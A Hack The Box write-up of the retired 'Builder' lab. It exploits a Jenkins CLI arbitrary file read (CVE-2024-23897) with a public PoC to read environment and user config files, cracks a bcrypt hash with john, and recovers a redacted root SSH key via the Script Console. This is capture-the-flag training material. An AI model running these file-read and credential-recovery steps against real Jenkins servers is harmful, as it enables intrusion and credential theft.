---
title: "HTB Builder - Writeup"
date: 2026-12-02
summary: "Jenkins CLI arbitrary file read, exposed account configuration and recovery of a stored root SSH private key."
category: "Hack The Box"
os: "Linux"
difficulty: "Medium"
tags: ["Jenkins", "CVE-2024-23897", "Arbitrary File Read", "Credential Exposure"]
status: "retired"
draft: false
---

![Builder machine icon](../../images/builder/machine-icon.png)

## Enumeration

I began with a full TCP port scan to identify the services running on Builder.

```bash
nmap 10.129.230.220 -Pn -sV -p- -T 5
```

```text
<snip>
Nmap scan report for 10.129.230.220
Host is up (0.17s latency).
Not shown: 65533 closed tcp ports (reset)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.6 (Ubuntu Linux; protocol 2.0)
8080/tcp open  http    Jetty 10.0.18
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Opening port 8080 revealed a Jenkins instance.

![Jenkins dashboard](../../images/builder/01-jenkins-dashboard.png)

The version was Jenkins 2.441, which is affected by CVE-2024-23897, an arbitrary file read vulnerability in the Jenkins CLI. Jenkins uses the `args4j` library to parse arguments, and its `@` file expansion feature could interpret a filename as a reference to file contents. Those contents could then be exposed through CLI responses.

## Initial Access

### Jenkins home directory

I first needed to determine where Jenkins stored its configuration. The process environment disclosed the home directory. We used Alexander Hagenah's `jenkins.py` PoC to verify the file-read issue in the lab.

```bash
python jenkins.py -t 10.129.230.220 -p 8080 -f /proc/self/environ
```

The relevant portion of the environment was:

```text
CVE-2024-23897 | Jenkins <= 2.441 & <= LTS 2.426.2 PoC and scanner.                                                                                                                 
Alexander Hagenah / @xaitax / ah@primepage.de"                                     🔍 Scanning http://10.129.230.220:8080
💣 Exploit Response from http://10.129.230.220:8080: 

ERROR: No such command HOSTNAME=0f52c222a4ccJENKINS_UC_EXPERIMENTAL=https://updates.jenkins.io/experimentalJAVA_HOME=/opt/java/openjdkJENKINS_INCREMENTALS_REPO_MIRROR=https://repo.jenkins-ci.org/incrementalsCOPY_REFERENCE_FILE_LOG=/var/jenkins_home/copy_reference_file.logPWD=/JENKINS_SLAVE_AGENT_PORT=50000JENKINS_VERSION=2.441HOME=/var/jenkins_homeLANG=C.UTF-8JENKINS_UC=https://updates.jenkins.ioSHLVL=0JENKINS_HOME=/var/jenkins_homeREF=/usr/share/jenkins/refPATH=/opt/java/openjdk/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin. Available commands are above.  
```

These are concatenated environment output, with unrelated variables omitted. Both `HOME` and `JENKINS_HOME` pointed to `/var/jenkins_home`.

### User enumeration

Jenkins stores its registered user mapping in `users/users.xml` under its home directory. I examined the mapping returned by the CLI file-read test. The response returned XML lines in its error messages and did not necessarily preserve the original XML order.

```bash
python jenkins.py -t 10.129.230.220 -p 8080 -f /var/jenkins_home/users/users.xml -c connect-node
```

```text
<snip>
<string>jennifer_12108429903186576833</string>: No such agent "      <string>jennifer_12108429903186576833</string>" exists.
<idToDirectoryNameMap class="concurrent-hash-map">: No such agent " <idToDirectoryNameMap class="concurrent-hash-map">" exists.
<entry>: No such agent "    <entry>" exists.
<string>jennifer</string>: No such agent "     <string>jennifer</string>" exists.
<version>1</version>: No such agent " <version>1</version>" exists.
<snip>
```

This identified a registered user, `jennifer`, which I also confirmed through the web interface.

![Registered Jenkins user Jennifer](../../images/builder/02-registered-user.png)

### User configuration exposure

Each registered Jenkins user has a configuration file. I examined Jennifer's configuration:

```bash
python jenkins.py -t 10.129.230.220 -p 8080 -f /var/jenkins_home/users/jennifer_12108429903186576833/config.xml -c connect-node
```

The file-read test returned the following account details:

```xml
<snip>
<id>jennifer</id>
<fullName>jennifer</fullName>
<emailAddress>jennifer@builder.htb</emailAddress>
<passwordHash>#jbcrypt:$2a$1xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx</passwordHash>
<seed><redacted></seed>
<timestamp>1707318554385</timestamp>
<snip>
```
This showed the bcrypt hash of jennifer's password which can be cracked using john the ripper

```bash
john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

```text
Using default input encoding: UTF-8
Loaded 1 password hash (bcrypt [Blowfish 32/64 X3])
Cost 1 (iteration count) is 1024 for all loaded hashes
Will run 6 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
<redacted>             (?)
<snip>
Session completed.
```

The recovered password allowed me to log in as Jennifer.

## Stored Credentials

I returned to the Jenkins credentials area that I had noticed earlier. There was a stored credential named `root` in the system credential store.

![Jenkins system credential store](../../images/builder/03-credentials.png)

### Script Console exposure

The administrative Script Console was accessible. so Using a Groovy script on the `/script` endpoint that queried the Jenkins credentials provider for SSH private key credentials at instance scope. Jenkins was able to return the decrypted key material to the script. The credential returned belonged to root.

```text
Username: root
Private Key: -----BEGIN OPENSSH PRIVATE KEY-----
<redacted>
-----END OPENSSH PRIVATE KEY-----
```

The complete private key has been removed.

### Alternative credential exposure

I also inspected the source of the credentials form. Although the interface concealed the credential, the source contained a hidden input named `_.privateKey` carrying an encrypted value.

```html
<span>Concealed for Confidentiality</span><input name="_.privateKey" type="hidden" value="{AQAAABAAAAowLrfCrZx9baWliwrtCiwCyztaYVoYdkPrn5qEEYDqj5<snip>"></div>
```

My notes identify the Jenkins `hudson.util.Secret` API as an alternative way to decrypt that value from inside the administrative Script Console. The encrypted credential blob is omitted as well as the plaintext key.

The documented result was recovery of the root SSH private key through Jenkins. This demonstrates the impact of the initial file-read vulnerability and the access available to the compromised Jenkins account. My original notes end at key recovery; they do not include a subsequent SSH login, a root shell transcript or flag evidence.
